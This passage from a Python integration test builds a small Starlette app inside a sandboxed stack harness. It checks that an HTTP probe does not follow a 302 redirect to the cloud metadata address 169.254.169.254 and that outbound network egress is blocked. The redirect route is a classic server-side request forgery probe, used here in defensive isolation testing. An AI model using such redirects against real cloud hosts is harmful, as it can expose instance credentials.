        "    return JSONResponse({'ok': True})\n\n"
        "async def redir(_req):\n"
        "    return RedirectResponse('http://169.254.169.254/latest/meta-data/', status_code=302)\n\n"
        "async def egress(_req):\n"
        "    blocked = False\n"
        "    try:\n"
        "        s = socket.create_connection(('1.1.1.1', 80), timeout=1.5)\n"
        "        s.close()\n"
        "    except OSError:\n"
        "        blocked = True\n"
        "    return JSONResponse({'egress_blocked': blocked})\n\n"
        "app = Starlette(routes=[\n"
        "    Route('/health', health),\n"
        "    Route('/redir', redir),\n"
        "    Route('/egress', egress),\n"
        "])\n",
        encoding="utf-8",
    )

    bp = detect_stack_blueprint(repo)
    assert bp is not None and bp.language == "python"

    task_id = f"v13-redir-{uuid4().hex[:10]}"
    stack_id = f"redir-{uuid4().hex[:8]}"
    try:
        async with ManagedLiveStack(
            bp,
            repo,
            task_id=task_id,
            stack_id=stack_id,
            client=client,
            startup_timeout=30.0,
        ) as stack:
            # 302 to external metadata IP is returned as-is, NEVER followed!
            redir = await stack.probe_http("GET", "/redir")
            assert redir["error"] is None
            assert redir["status_code"] == 302
            loc = {k.lower(): v for k, v in redir["headers"].items()}.get("location")
            assert loc == "http://169.254.169.254/latest/meta-data/"

            # Zero public egress inside the internal=True network!
            egress = await stack.probe_http("GET", "/egress")
            assert egress["error"] is None
            assert egress["status_code"] == 200
            assert json.loads(egress["body_preview"])["egress_blocked"] is True

        _assert_zero_stack_leaks(client, task_id=task_id, stack_id=stack_id)
    finally:
        client.close()
